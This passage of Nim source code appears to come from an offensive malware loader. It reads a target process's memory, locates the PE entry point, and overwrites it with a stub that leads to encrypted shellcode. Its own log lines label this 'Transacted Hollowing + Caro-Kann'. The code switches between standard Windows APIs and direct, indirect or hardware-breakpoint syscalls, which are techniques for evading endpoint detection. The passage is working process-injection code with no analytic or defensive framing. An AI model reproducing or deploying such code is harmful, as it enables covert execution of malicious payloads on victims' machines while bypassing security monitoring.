        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtReadVirtualMemory(pi.hProcess, ptrImageBase, addr imageBaseBytes, sizeof(PVOID), addr nBytes)
          if status != 0: return false
        else:
          if ReadProcessMemory(pi.hProcess, ptrImageBase, addr imageBaseBytes, sizeof(PVOID), addr nBytes) == 0:
            return false

        var imageBaseAddress = cast[PVOID](cast[int64](imageBaseBytes))

        var peData: array[0x200, byte]
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtReadVirtualMemory(pi.hProcess, imageBaseAddress, addr peData, len(peData), addr nBytes)
          if status != 0: return false
        else:
          if ReadProcessMemory(pi.hProcess, imageBaseAddress, addr peData, len(peData), addr nBytes) == 0:
            return false

        var e_lfanew: uint32
        copyMem(addr e_lfanew, addr peData[0x3c], 4)
        var entrypointRva: uint32
        copyMem(addr entrypointRva, addr peData[cast[int](e_lfanew + 0x28)], 4)
        var entrypointAddress = cast[PVOID](cast[uint64](imageBaseAddress) + entrypointRva)

        when defined(VERBOSE):
          echo &"[+] Entry point: {cast[uint64](entrypointAddress):#x}"

        # Step 5: Write stub to entry point (RW → write → RX)
        var protectAddress = entrypointAddress
        var stubLength = cast[SIZE_T](stubData.len)
        var oldProtect: ULONG

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtProtectVirtualMemory(pi.hProcess, addr protectAddress, addr stubLength,
                                          PAGE_READWRITE, addr oldProtect)
          if status != 0: return false
          status = NtWriteVirtualMemory(pi.hProcess, entrypointAddress,
                                        unsafeAddr stubData[0], stubData.len, addr nBytes)
          if status != 0: return false
          protectAddress = entrypointAddress
          stubLength = cast[SIZE_T](stubData.len)
          status = NtProtectVirtualMemory(pi.hProcess, addr protectAddress, addr stubLength,
                                          PAGE_EXECUTE_READ, addr oldProtect)
          if status != 0: return false
        else:
          var tmpProt: DWORD
          if VirtualProtectEx(pi.hProcess, entrypointAddress, stubData.len,
                             PAGE_READWRITE, addr tmpProt) == 0: return false
          if WriteProcessMemory(pi.hProcess, entrypointAddress,
                               unsafeAddr stubData[0], stubData.len, addr nBytes) == 0: return false
          if VirtualProtectEx(pi.hProcess, entrypointAddress, stubData.len,
                             PAGE_EXECUTE_READ, addr tmpProt) == 0: return false

        when defined(VERBOSE):
          echo "[+] Transacted Hollowing + Caro-Kann complete"
          echo &"[*] Stub at entry point, encrypted shellcode at: {cast[uint64](shellcodeAddr):#x}"

        return true
